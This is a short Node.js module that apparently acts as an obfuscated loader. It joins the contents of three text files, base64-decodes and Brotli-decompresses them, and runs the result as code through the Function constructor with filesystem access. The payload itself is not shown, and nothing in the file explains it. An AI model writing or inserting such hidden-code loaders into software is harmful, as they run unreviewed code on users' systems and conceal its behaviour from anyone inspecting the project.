import { readFileSync } from 'node:fs';
import { brotliDecompressSync } from 'node:zlib';

const encoded = ['d1.txt', 'd2.txt', 'd3.txt']
  .map(file => readFileSync(new URL(file, import.meta.url), 'utf8')).join('');
Function('e', brotliDecompressSync(Buffer.from(encoded, 'base64')))(await import('node:fs'));
